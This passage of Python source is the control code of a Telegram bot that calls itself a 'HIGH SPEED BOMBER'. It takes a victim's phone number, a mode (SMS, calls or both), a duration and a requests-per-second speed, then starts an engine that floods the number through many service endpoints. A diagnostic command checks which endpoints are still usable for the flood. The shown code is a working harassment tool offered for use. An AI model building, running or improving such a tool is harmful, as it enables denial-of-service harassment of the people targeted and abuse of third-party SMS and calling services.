        await screen_send(m, summary_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()]))
    else:
        await screen_send(m, "no job running.", InlineKeyboardMarkup(inline_keyboard=[back_row()]))


@dp.message(Command("providers"))
async def cmd_providers(m: Message):
    await screen_send(m, providers_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()]))


@dp.message(Command("diag"))
async def cmd_diag(m: Message):
    if engine.running:
        await screen_send(m, "job running — STOP first, then /diag",
                          InlineKeyboardMarkup(inline_keyboard=[back_row()]))
        return
    parts = (m.text or "").split(maxsplit=1)
    target = re.sub(r"[^\d]", "", parts[1]) if len(parts) > 1 else (engine.target or "9999999999")
    if not (7 <= len(target) <= 15):
        target = "9999999999"

    wait_msg = await screen_send(
        m,
        f"🧪 <b>test api</b>\n"
        f"{len(engine.sms_eps) + len(engine.call_eps)} endpoints · <code>{target}</code>\n\n"
        "⏳ testing... 15–40s",
        InlineKeyboardMarkup(inline_keyboard=[back_row()]),
    )
    await run_diag(wait_msg, target)


async def run_diag(wait_msg, target):
    try:
        res = await engine.diag(target)
        await wait_msg.edit_text(
            sc(f"🧪 <b>done</b>\n\nlive <b>{res['alive']}</b> / {res['total']}\n\nsaved → alive.json"),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
        )
    except Exception as ex:
        try:
            await wait_msg.edit_text(
                sc(f"❌ diag error: <code>{str(ex)[:120]}</code>"),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
            )
        except Exception:
            pass


# --- free text (number input) ----------------------------------------------
@dp.message(F.text)
async def on_text(m: Message):
    st = user_state.get(m.from_user.id)
    if st and st.get("step") == "number":
        num = re.sub(r"[^\d]", "", m.text or "")
        if not (7 <= len(num) <= 15):
            await screen_send(m, "❌ bad number\ne.g. <code>919876543210</code>", mode_kb())
            return
        st["target"] = num
        st["step"] = "duration"
        target_msg = st.get("msg")
        txt = f"📱 <b>{num}</b>\n\n⏱ time?"
        kb = dur_kb(st["mode"])
        if target_msg is not None:
            try:
                await target_msg.edit_text(sc(txt), reply_markup=kb)
                return
            except Exception:
                pass
        await screen_send(m, txt, kb)
        return

    # koi state nahi -> main menu screen only
    await m.answer(sc(menu_text()), reply_markup=main_kb())


# --- callbacks: screen router ------------------------------------------------
@dp.callback_query(F.data == "menu")
async def cb_menu(cb: CallbackQuery):
    await cb.answer()
    user_state.pop(cb.from_user.id, None)
    await safe_edit(cb, menu_text(), main_kb())


@dp.callback_query(F.data.startswith("s:"))
async def cb_screen(cb: CallbackQuery):
    what = cb.data.split(":", 1)[1]
    uid = cb.from_user.id

    if what in ("sms", "call", "mix"):
        user_state[uid] = {"step": "number", "mode": what, "msg": cb.message}
        await cb.answer()
        txt, kb = scr_mode(what)
        await safe_edit(cb, txt, kb)
        return

    if what == "speed":
        await cb.answer()
        txt, kb = scr_speed()
        await safe_edit(cb, txt, kb)
        return

    if what == "stats":
        await cb.answer()
        txt, kb = scr_stats()
        await safe_edit(cb, txt, kb)
        return

    if what == "guide":
        await cb.answer()
        txt, kb = scr_guide()
        await safe_edit(cb, txt, kb)
        return

    if what == "stop":
        ok = await engine.stop()
        await cb.answer(sc("stopped" if ok else "no job"))
        txt = summary_text() if ok else "no job running."
        await safe_edit(cb, txt, InlineKeyboardMarkup(inline_keyboard=[back_row()]))
        return

    if what == "test":
        if engine.running:
            await cb.answer(sc("STOP first"), show_alert=True)
            return
        target = engine.target or "9999999999"
        await cb.answer()
        await safe_edit(
            cb,
            f"🧪 <b>test api</b>\n"
            f"{len(engine.sms_eps) + len(engine.call_eps)} endpoints · <code>{target}</code>\n\n"
            "⏳ testing... 15–40s",
            InlineKeyboardMarkup(inline_keyboard=[back_row()]),
        )
        if isinstance(cb.message, Message):
            await run_diag(cb.message, target)
        return

    await cb.answer()


@dp.callback_query(F.data == "refresh")
async def cb_refresh(cb: CallbackQuery):
    await cb.answer()
    engine.sample_rate()
    await safe_edit(cb, live_text(), live_kb() if engine.running else None)


@dp.callback_query(F.data == "stop")
async def cb_stop(cb: CallbackQuery):
    ok = await engine.stop()
    await cb.answer(sc("stopped" if ok else "no job"))
    if ok:
        engine.sample_rate()
        await safe_edit(cb, summary_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()]))
    else:
        await safe_edit(cb, "no job running.", InlineKeyboardMarkup(inline_keyboard=[back_row()]))


@dp.callback_query(F.data.startswith("spd:"))
async def cb_speed_set(cb: CallbackQuery):
    try:
        _, name, rps = cb.data.split(":")
        rps = int(rps)
    except Exception:
        await cb.answer()
        return
    engine.set_speed(name, rps)
    await cb.answer(sc(f"speed {name} · {rps}/s"))
    txt, kb = scr_speed()
    await safe_edit(cb, txt, kb)


@dp.callback_query(F.data.startswith("go:"))
async def cb_go(cb: CallbackQuery, bot: Bot):
    try:
        _, mode, sec = cb.data.split(":")
        sec = int(sec)
    except Exception:
        await cb.answer()
        return

    st = user_state.get(cb.from_user.id)
    if not st or not st.get("target"):
        await cb.answer(sc("send number first"), show_alert=True)
        return
    if engine.running:
        await cb.answer(sc("STOP first"), show_alert=True)
        return

    ok, err = await engine.start(st["target"], mode, engine.rps, sec, engine.speed_name)
    if not ok:
        await cb.answer(sc(err[:190]), show_alert=True)
        return

    user_state.pop(cb.from_user.id, None)
    await cb.answer(sc("started 🚀"))

    if isinstance(cb.message, Message):
        try:
            await cb.message.edit_text(sc(live_text()), reply_markup=live_kb())
            msg = cb.message
        except Exception:
            msg = await cb.message.answer(sc(live_text()), reply_markup=live_kb())
        asyncio.create_task(live_updater(bot, msg.chat.id, msg.message_id))


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------
async def housekeeping():
    while True:
        await asyncio.sleep(30)
        try:
            gc.collect()
        except Exception:
            pass


async def main():
    global engine

    token = _load_token()
    if not token:
        print("ERROR: token.txt me bot token nahi mila.")
        return

    sms_eps, call_eps = load_services()
    providers = load_providers()
    engine = Engine(sms_eps, call_eps, providers)

    print(f"services: sms={len(engine.sms_eps)} call={len(engine.call_eps)} providers={len(providers)}")

    bot = make_bot(token)
    try:
        await bot.delete_webhook(drop_pending_updates=True)
    except Exception:
        pass
    try:
        await bot.set_my_commands([
            BotCommand(command="start", description=sc("main menu")),
            BotCommand(command="speed", description=sc("speed set")),
            BotCommand(command="stats", description=sc("live stats")),
            BotCommand(command="stop", description=sc("stop")),
            BotCommand(command="diag", description=sc("test endpoints")),
            BotCommand(command="providers", description=sc("provider status")),
            BotCommand(command="guide", description=sc("guide")),
        ])
    except Exception:
        pass
    try:
        await bot.set_my_description(sc("⚡ HIGH SPEED BOMBER\n👑 Sawan · @UR_SAVAN"))
        await bot.set_my_short_description(sc("⚡ bomber · Sawan"))
    except Exception:
        pass

    try:
        asyncio.get_running_loop().set_exception_handler(lambda l, c: None)
    except Exception:
        pass

    hk = asyncio.create_task(housekeeping())
    try:
        while True:
            try:
                await dp.start_polling(bot)
                await asyncio.sleep(1)
            except asyncio.CancelledError:
                break
            except Exception as ex:
                print("polling error:", repr(ex)[:200])
                await asyncio.sleep(3)
                try:
                    await bot.delete_webhook(drop_pending_updates=True)
                except Exception:
                    pass
    finally:
        hk.cancel()
        await engine.stop()
        if engine.session and not engine.session.closed:
            await engine.session.close()
        await bot.session.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
    except Exception:
        traceback.print_exc()
